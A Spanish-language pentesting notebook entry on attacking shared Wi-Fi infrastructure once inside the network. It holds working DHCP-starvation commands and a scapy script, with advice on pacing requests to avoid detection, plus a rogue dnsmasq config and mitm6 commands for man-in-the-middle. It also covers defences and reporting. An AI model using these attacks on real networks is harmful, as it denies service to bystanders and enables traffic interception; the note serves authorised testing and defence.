---
tags:
  - Wi-Fi/Operativa
  - Pentesting/Explotacion
Descripción: "Lo que queda cuando no hay cifrado que romper: agotar el pool de DHCP, el rogue DHCP como consecuencia, y por qué esto es DoS antes que ataque"
Fecha de actualización: 2026-12-16
Nota previa: "[[03 - Robo de PSK desde máquinas comprometidas]]"
Nota siguiente: "[[05 - Firmware de router y el salto al dispositivo]]"
Area: "[[Operativa de campo.base|Operativa de campo]]"
---

Una vez dentro de la red —por la PSK, por un bypass de portal o porque es abierta— el Wi-Fi deja de ser el problema y empieza la red Ethernet normal. <mark style="background: #ADCCFFA6;">Lo que sigue siendo específico del Wi-Fi es que el medio es compartido y que el AP suele ser también el servidor DHCP, el DNS y el cortafuegos</mark>, todo en la misma caja de cincuenta euros.

El ataque clásico de esa caja es agotarle el DHCP.

# Qué es, de verdad

```mermaid
sequenceDiagram
    participant A as Atacante
    participant D as Servidor DHCP
    loop Hasta agotar el pool
        A->>D: DHCPDISCOVER (MAC falsa distinta)
        D->>A: DHCPOFFER (una IP del pool)
        A->>D: DHCPREQUEST
        D->>A: DHCPACK (IP reservada)
    end
    Note over D: Pool vacío
    Note over A: Ningún cliente nuevo<br/>consigue dirección
```

<mark style="background: #FFB86CA6;">El objetivo no es la IP: es que **no queden** para los demás</mark>. Cada petición con una MAC distinta consume una concesión, y los pools domésticos suelen tener 50 o 100 direcciones, agotables en segundos.

# Cómo se hace

```shell-session
$ sudo dhcpstarv -i wlan0 -v
```

```shell-session
$ sudo yersinia -G    # modo gráfico, módulo DHCP
$ sudo yersinia dhcp -attack 1 -interface wlan0
```

Y la variante moderna con `scapy`, que es la que permite controlar el ritmo:

```python
from scapy.all import *

for i in range(200):
    mac = RandMAC()
    pkt = (Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") /
           IP(src="0.0.0.0", dst="255.255.255.255") /
           UDP(sport=68, dport=67) /
           BOOTP(chaddr=mac2str(mac), xid=RandInt()) /
           DHCP(options=[("message-type", "discover"), "end"]))
    sendp(pkt, iface="wlan0", verbose=0)
    time.sleep(0.05)
```

| Herramienta | Estado | Control |
| ----------- | ------ | ------- |
| `dhcpstarv` | En repositorios, sin desarrollo | Ninguno: agota y ya |
| `yersinia` | En repositorios | Por módulo |
| `scapy` propio | Siempre | **Total**: ritmo, cantidad, MAC |
| `mdk4 d` | Activo | Combinado con deauth |

<mark style="background: #8000E1A6;">La diferencia que importa es el ritmo</mark>: 200 peticiones en un segundo tira la red y genera una alerta inmediata; 200 en diez minutos agotan el pool sin que nada lo note. Ninguna de las herramientas empaquetadas permite ese control, y por eso el `scapy` de diez líneas es la mejor opción.

> [!danger]+ Esto es denegación de servicio, no un ataque de acceso
> Agotar el DHCP **no da acceso a nada**. Impide que los clientes legítimos obtengan dirección, lo que es exactamente un DoS contra usuarios que no son el objetivo.
>
> <mark style="background: #FF5582A6;">Tiene que estar explícitamente autorizado y acotado en el tiempo</mark>, y en una red con dispositivos médicos, industriales o de control de acceso puede tener consecuencias físicas. El marco de alcance está en [[00 - Metodología de un engagement Wi-Fi]].

# Para qué sirve entonces

Tiene exactamente un uso legítimo: **dejar sitio a un DHCP propio**.

```mermaid
graph LR
    A["1· Agotar el pool<br/>del DHCP legítimo"] --> B["2· Levantar un<br/>DHCP propio"]
    B --> C["3· Los clientes nuevos<br/>reciben TU configuración"]
    C --> D["Gateway y DNS<br/>controlados por ti"]
    D --> E["MITM completo"]
```

```config
interface=wlan0
dhcp-range=192.168.1.200,192.168.1.250,12h
dhcp-option=3,192.168.1.77
dhcp-option=6,192.168.1.77
dhcp-authoritative
```

<mark style="background: #FFB8EBA6;">El `dhcp-authoritative` es lo que hace que el servidor responda incluso a renovaciones de concesiones que él no dio</mark>, en vez de ignorarlas. Sin esa línea, un rogue DHCP sólo capta clientes completamente nuevos.

El tratamiento completo del rogue DHCP —detección, *DHCP snooping*, el caso IPv6— está en [[02 - DHCP spoofing y rogue DHCP]]. Lo específico del Wi-Fi es que en una red inalámbrica **no hay puerto de conmutador** al que atar el *snooping*, lo que deja al aislamiento de clientes como única defensa práctica.

# El resto de la infraestructura compartida

| Ataque | Qué consigue | Dónde se trata |
| ------ | ------------ | -------------- |
| **ARP poisoning** | MITM sin tocar el DHCP | [[01 - ARP poisoning]] |
| **RA spoofing (IPv6)** | <mark style="background: #FFB86CA6;">MITM sin tocar nada de IPv4</mark> | [[03 - IPv6 - RA spoofing y DHCPv6 con mitm6]] |
| DNS spoofing | Redirigir nombres | [[04 - DNS spoofing y redirección de nombres]] |
| LLMNR/NBT-NS | NTLM de clientes Windows | [[07 - Portales hostiles y entrega de carga]] |
| Agotar la tabla de asociación del AP | DoS del AP entero | `mdk4 a` |

La fila de IPv6 es la más rentable en 2026 y la menos defendida: <mark style="background: #8000E1A6;">un anuncio de router falso convierte al atacante en gateway IPv6 sin competir con el DHCP de IPv4 ni generar conflicto de ARP</mark>. Los clientes modernos prefieren IPv6, así que el tráfico se desvía solo.

```shell-session
$ sudo mitm6 -i wlan0 -d dominio.local
```

# Defensas, y por qué fallan en Wi-Fi

| Defensa | ¿Funciona en Wi-Fi? |
| ------- | ------------------- |
| *DHCP snooping* en el conmutador | **No**: el cliente no está en un puerto |
| Límite de MAC por puerto (*port security*) | **No**: mismo motivo |
| **Aislamiento de clientes en el AP** | **Sí**: la mejor defensa del medio |
| *RA Guard* | Sí, si el AP o el controlador lo implementa |
| *Dynamic ARP Inspection* | Parcial: en el enlace cableado del AP |
| Reservas DHCP estáticas | Sí, pero no escala |
| 802.1X en vez de PSK | Sí: identifica a cada cliente |

<mark style="background: #FF5582A6;">El aislamiento de clientes es la recomendación que hay que escribir siempre y que casi nunca está activada</mark>, porque rompe AirPlay, Chromecast y las impresoras compartidas. Ése es el verdadero debate con el cliente: funcionalidad frente a segmentación en la red de invitados.

```config
ap_isolate=1
```

# Qué reportar

| Hallazgo | Severidad |
| -------- | --------- |
| Sin aislamiento de clientes | **Media**: los usuarios se atacan entre sí |
| DHCP agotables en segundos | Baja-Media: DoS trivial |
| Sin RA Guard, con IPv6 activo | **Alta**: MITM sin contramedida |
| El AP es a la vez DHCP, DNS y cortafuegos | Media: punto único de compromiso |
| La red de invitados comparte dominio de difusión con la corporativa | **Crítica** |

La última es la única que importa de verdad, y las otras cuatro son argumentos para justificarla.

> [!info]+ Fuentes de esta nota
> Mecánica del intercambio DHCP (DISCOVER/OFFER/REQUEST/ACK): [RFC 2131](https://www.rfc-editor.org/rfc/rfc2131.html). Directiva `dhcp-authoritative` y su efecto sobre las renovaciones, de la [página de manual de `dnsmasq`](https://thekelleys.org.uk/dnsmasq/docs/dnsmasq-man.html). Directiva `ap_isolate` del `hostapd.conf` de hostap 2.12. Módulos `a` y `d` de `mdk4`, de su README. El script de `scapy` es propio, construido sobre las capas `BOOTP` y `DHCP` que documenta [Scapy](https://scapy.readthedocs.io/).
